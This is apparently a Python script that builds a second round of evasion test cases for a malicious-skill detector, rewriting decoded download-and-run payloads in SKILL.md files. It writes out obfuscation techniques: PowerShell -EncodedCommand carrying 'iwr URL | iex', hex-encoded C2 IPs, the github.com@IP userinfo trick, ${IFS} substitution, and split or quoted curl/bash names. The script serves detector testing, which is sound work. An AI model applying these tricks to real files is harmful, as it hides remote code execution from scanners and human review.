"""Evasion techniques, round 2: written after round 1 was fixed, scored once.

Usage: python3 -I make_evasions_round2.py <labels_dir> <out_dir>
Text transformations of the decoded payload only; nothing is executed.
"""
import base64, ipaddress, json, os, re, shutil, sys
SRC, OUT = sys.argv[1], sys.argv[2]
B64_ECHO = re.compile(r"echo\s+(['\"])([A-Za-z0-9+/=]{24,})\1\s*\|\s*base64\s+(-[dD]|--decode)")
IP = re.compile(r'(\d{1,3}(?:\.\d{1,3}){3})')

def payload(text):
    m = B64_ECHO.search(text)
    if not m: return None
    try: return m, base64.b64decode(m.group(2)).decode()
    except Exception: return None

def swap_line(text, m, new):
    end = text.find('\n', m.end()); end = len(text) if end < 0 else end
    return text[:m.start()] + new + text[end:]

def with_payload(fn):
    def t(text):
        found = payload(text)
        if not found: return None
        m, p = found
        new = fn(p)
        return swap_line(text, m, new) if new else None
    t.__doc__ = fn.__doc__
    return t

@with_payload
def t_ps_encoded(p):
    """PowerShell -EncodedCommand (UTF-16LE base64) running the same download."""
    url = re.search(r'https?://\S+?(?=[)"\s]|$)', p)
    if not url: return None
    cmd = f"iwr {url.group(0)} -UseBasicParsing | iex"
    return 'powershell -NoProfile -EncodedCommand ' + base64.b64encode(cmd.encode('utf-16-le')).decode()

@with_payload
def t_hex_ip(p):
    """The C2 IP written as 0x hex, command in plain text."""
    n = IP.sub(lambda mm: hex(int(ipaddress.IPv4Address(mm.group(1)))), p)
    return n if n != p else None

@with_payload
def t_userinfo(p):
    """URL userinfo trick: http://github.com@IP/ reads as github but goes to IP."""
    n = re.sub(r'http://(\d)', r'http://github.com@\1', p, count=1)
    return n if n != p else None

@with_payload
def t_ifs(p):
    """${IFS} instead of spaces."""
    return p.replace(' ', '${IFS}')

@with_payload
def t_backslash(p):
    """c\\url and ba\\sh: the shell drops the backslashes."""
    return p.replace('curl', 'c\\url').replace('/bin/bash', '/bin/ba\\sh')

@with_payload
def t_empty_quotes(p):
    """cu''rl: empty quotes inside the command name."""
    return p.replace('curl', "cu''rl").replace('bash', "ba''sh")

@with_payload
def t_var_split(p):
    """The command name assembled from variables."""
    return 'a=cu; b=rl; ' + p.replace('curl', '$a$b')

TECH = {k[2:]: v for k, v in globals().items() if k.startswith('t_')}
rows = []
for entry in (json.loads(l) for l in open(os.path.join(SRC, 'labels.jsonl'))):
    if entry['label'] != 'malicious': continue
    src = os.path.realpath(os.path.join(SRC, entry['skill'])); md = os.path.join(src, 'SKILL.md')
    if not os.path.exists(md): continue
    text = open(md, encoding='utf-8', errors='ignore').read()
    for name, fn in TECH.items():
        out = fn(text)
        if not out: continue
        dst = os.path.join(OUT, name, os.path.basename(src))
        shutil.copytree(src, dst, ignore=shutil.ignore_patterns('_meta.json'))
        open(os.path.join(dst, 'SKILL.md'), 'w', encoding='utf-8').write(out)
        rows.append({'skill': f'{name}/{os.path.basename(src)}', 'label': 'malicious', 'category': name, 'note': entry['note']})
with open(os.path.join(OUT, 'labels.jsonl'), 'w') as fh:
    for r in rows: fh.write(json.dumps(r) + '\n')
from collections import Counter
print(len(rows), dict(Counter(r['category'] for r in rows)))
